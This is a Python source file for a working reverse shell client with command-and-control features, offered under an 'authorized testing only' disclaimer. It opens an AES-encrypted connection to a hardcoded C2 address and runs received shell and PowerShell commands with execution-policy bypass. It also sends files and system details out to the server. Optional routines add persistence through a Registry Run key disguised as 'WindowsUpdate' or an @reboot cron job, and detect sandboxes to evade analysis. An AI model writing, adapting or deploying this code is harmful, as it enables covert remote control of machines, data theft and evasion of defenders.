#!/usr/bin/env python3
"""
Advanced Reverse Shell Client  
==============================
Professional penetration testing client with C2 capabilities.

⚠️ LEGAL DISCLAIMER ⚠️
This tool is designed EXCLUSIVELY for:
- Authorized penetration testing  
- Security research in controlled environments
- Educational purposes with explicit permission

Unauthorized use is ILLEGAL and punishable under computer fraud and abuse laws.
Use only on systems you own or have written authorization to test.

Author: Sergios9494
GitHub: https://github.com/Sergios9494
License: Educational Use Only
"""

import socket
import sys
import os
import json
import subprocess
import time
import base64
import threading
import platform
import uuid
from typing import Optional, Dict, Any
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

# ==================== CONFIGURATION ====================
class Config:
    """Client configuration"""
    C2_HOST = '192.168.1.102'  # Change to your C2 server IP
    C2_PORT = 4444
    AES_KEY = b'ThisIsA32ByteIVForAES256Encrypt!'  # Must match server!
    AES_IV = b'ThisIsA16ByteIV!'                    # Must match server!
    RECONNECT_DELAY = 5
    MAX_BUFFER = 4096

# ==================== ENCRYPTION ====================
class CryptoHandler:
    """Handle AES encryption/decryption"""
    
    @staticmethod
    def encrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
        """Encrypt data using AES-256-CBC"""
        cipher = AES.new(key, AES.MODE_CBC, iv)
        encrypted_data = cipher.encrypt(pad(data, AES.block_size))
        return base64.b64encode(encrypted_data)

    @staticmethod
    def decrypt(encrypted_data: bytes, key: bytes, iv: bytes) -> bytes:
        """Decrypt AES-256-CBC data"""
        cipher = AES.new(key, AES.MODE_CBC, iv)
        decrypted_data = unpad(cipher.decrypt(base64.b64decode(encrypted_data)), AES.block_size)
        return decrypted_data

# ==================== CLIENT ====================
class ReverseShellClient:
    """Reverse shell client with C2 capabilities"""
    
    def __init__(self, host: str, port: int):
        self.host = host
        self.port = port
        self.connection: Optional[socket.socket] = None
        self.crypto = CryptoHandler()
        self.exit_requested = False
        self.current_dir = os.getcwd()
        
    def connect(self) -> bool:
        """Connect to C2 server"""
        while not self.exit_requested:
            try:
                self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.connection.connect((self.host, self.port))
                return True
            except socket.error as e:
                time.sleep(Config.RECONNECT_DELAY)
        return False

    def send(self, data: Any) -> bool:
        """Send data to C2 server"""
        try:
            if not self.connection:
                return False
            json_data = json.dumps(data)
            encrypted_data = self.crypto.encrypt(json_data.encode('utf-8'), Config.AES_KEY, Config.AES_IV)
            self.connection.send(encrypted_data)
            return True
        except Exception as e:
            return False

    def receive(self) -> Optional[Any]:
        """Receive data from C2 server"""
        encrypted_data = b''
        while True:
            try:
                if not self.connection:
                    return None
                chunk = self.connection.recv(Config.MAX_BUFFER)
                if not chunk:
                    return None
                encrypted_data += chunk
                decrypted = self.crypto.decrypt(encrypted_data, Config.AES_KEY, Config.AES_IV)
                return json.loads(decrypted.decode('utf-8'))
            except ValueError:
                continue
            except Exception as e:
                return None

    def execute_command(self, command: str) -> str:
        """Execute system command"""
        try:
            if platform.system() == "Windows" and command.startswith('powershell'):
                ps_command = [
                    'powershell', '-NoProfile', '-ExecutionPolicy', 
                    'Bypass', '-Command', command[len('powershell '):]
                ]
                process = subprocess.run(ps_command, capture_output=True, text=True, timeout=30)
            else:
                process = subprocess.run(
                    command, shell=True, capture_output=True, 
                    text=True, timeout=30, cwd=self.current_dir
                )
            
            if process.returncode != 0:
                return f"Error: {process.stderr.strip()}" if process.stderr else "Command failed"
            return process.stdout.strip() if process.stdout else "Command executed successfully"
        
        except subprocess.TimeoutExpired:
            return "Error: Command timed out"
        except Exception as e:
            return f"Error: {str(e)}"

    def handle_download(self, file_path: str) -> None:
        """Handle file download request"""
        try:
            if os.path.exists(file_path):
                with open(file_path, 'rb') as f:
                    file_data = base64.b64encode(f.read()).decode('utf-8')
                self.send({"file_data": file_data})
            else:
                self.send({"error": "File does not exist"})
        except Exception as e:
            self.send({"error": f"Download failed: {str(e)}"})

    def handle_upload(self, file_data: Dict) -> None:
        """Handle file upload request"""
        try:
            with open(file_data['file_name'], 'wb') as f:
                f.write(base64.b64decode(file_data['file_data']))
            self.send("File uploaded successfully")
        except Exception as e:
            self.send(f"Upload failed: {str(e)}")

    def handle_cd(self, path: str) -> None:
        """Handle directory change"""
        try:
            os.chdir(path)
            self.current_dir = os.getcwd()
            self.send(f"Changed directory to: {self.current_dir}")
        except FileNotFoundError:
            self.send(f"Directory not found: {path}")
        except Exception as e:
            self.send(f"Error: {str(e)}")

    def check_privileges(self) -> str:
        """Check if running with admin/root privileges"""
        try:
            if platform.system() == "Windows":
                import ctypes
                is_admin = ctypes.windll.shell32.IsUserAnAdmin()
                return "Running with administrative privileges" if is_admin else "Running with user privileges"
            else:
                return "Running as root" if os.geteuid() == 0 else "Running as regular user"
        except:
            return "Could not determine privilege level"

    def get_system_info(self) -> Dict[str, str]:
        """Get system information"""
        try:
            info = {
                'platform': platform.system(),
                'platform-release': platform.release(),
                'platform-version': platform.version(),
                'architecture': platform.machine(),
                'hostname': socket.gethostname(),
                'ip-address': socket.gethostbyname(socket.gethostname()),
                'processor': platform.processor(),
            }
            
            try:
                import psutil
                info['ram'] = f"{round(psutil.virtual_memory().total / (1024.0 ** 3))} GB"
            except ImportError:
                info['ram'] = "N/A (psutil not installed)"
            
            return info
        except Exception as e:
            return {"error": str(e)}

    def run(self) -> None:
        """Main client loop"""
        # Connect to C2
        if not self.connect():
            return
        
        # Send initial connection info
        try:
            info = {
                "type": "connection",
                "hostname": socket.gethostname(),
                "os": platform.system(),
                "user": os.getenv('USER') or os.getenv('USERNAME') or "unknown"
            }
            self.send(info)
        except:
            pass
        
        # Main command loop
        while not self.exit_requested:
            try:
                command = self.receive()
                
                if command is None:
                    # Connection lost, reconnect
                    if not self.connect():
                        break
                    continue
                
                # Handle string commands
                if isinstance(command, str):
                    if command == 'exit':
                        self.exit_requested = True
                        break
                    
                    elif command == 'check_priv':
                        result = self.check_privileges()
                        self.send(result)
                    
                    elif command.startswith('cd '):
                        path = command[3:].strip()
                        self.handle_cd(path)
                    
                    elif command.startswith('download '):
                        file_path = command[9:].strip()
                        self.handle_download(file_path)
                    
                    elif command == 'steal_info':
                        info = self.get_system_info()
                        self.send({"message": "System information", "info": info})
                    
                    else:
                        # Execute as system command
                        result = self.execute_command(command)
                        self.send(result)
                
                # Handle dict commands (like upload)
                elif isinstance(command, dict):
                    if command.get('action') == 'upload':
                        self.handle_upload(command)
                    else:
                        self.send("Unknown command format")
                
            except KeyboardInterrupt:
                break
            except Exception as e:
                self.send(f"Error: {str(e)}")
                time.sleep(1)
        
        # Cleanup
        if self.connection:
            try:
                self.connection.close()
            except:
                pass

# ==================== STEALTH FEATURES ====================
class StealthFeatures:
    """Optional stealth and persistence features for advanced testing"""
    
    @staticmethod
    def add_persistence_windows() -> bool:
        """Add Windows persistence (Registry Run key)"""
        try:
            if platform.system() != "Windows":
                return False
            
            import winreg as reg
            file_path = os.path.abspath(sys.argv[0])
            key = reg.HKEY_CURRENT_USER
            key_value = r"Software\Microsoft\Windows\CurrentVersion\Run"
            
            open_key = reg.OpenKey(key, key_value, 0, reg.KEY_ALL_ACCESS)
            reg.SetValueEx(open_key, "WindowsUpdate", 0, reg.REG_SZ, file_path)
            reg.CloseKey(open_key)
            return True
        except Exception:
            return False
    
    @staticmethod
    def add_persistence_linux() -> bool:
        """Add Linux persistence (cron job)"""
        try:
            if platform.system() != "Linux":
                return False
            
            script_path = os.path.abspath(sys.argv[0])
            cron_line = f"@reboot python3 {script_path} &\n"
            
            # Add to user crontab
            os.system(f'(crontab -l 2>/dev/null; echo "{cron_line}") | crontab -')
            return True
        except Exception:
            return False
    
    @staticmethod
    def is_sandbox() -> bool:
        """Detect if running in sandbox/VM"""
        try:
            import psutil
            
            # Check for VM artifacts
            vm_artifacts = [
                'vmware', 'vbox', 'virtualbox', 'qemu', 'xen',
                'parallels', 'vmtoolsd', 'vboxtray'
            ]
            
            # Check running processes
            for proc in psutil.process_iter(['name']):
                try:
                    proc_name = proc.info['name'].lower()
                    if any(vm in proc_name for vm in vm_artifacts):
                        return True
                except:
                    continue
            
            # Check hardware resources
            if psutil.cpu_count() <= 2 or psutil.virtual_memory().total <= 2 * 1024 * 1024 * 1024:
                return True
            
            return False
        except:
            return False

# ==================== MAIN ====================
def main():
    """Main entry point"""
    
    # Optional: Check for sandbox (comment out if not needed)
    # if StealthFeatures.is_sandbox():
    #     print("Sandbox detected, exiting...")
    #     sys.exit(0)
    
    # Optional: Add persistence (comment out if not needed)
    # if platform.system() == "Windows":
    #     StealthFeatures.add_persistence_windows()
    # elif platform.system() == "Linux":
    #     StealthFeatures.add_persistence_linux()
    
    # Create and run client
    client = ReverseShellClient(Config.C2_HOST, Config.C2_PORT)
    
    try:
        client.run()
    except KeyboardInterrupt:
        pass
    except Exception as e:
        pass
    finally:
        sys.exit(0)

if __name__ == '__main__':
    main()
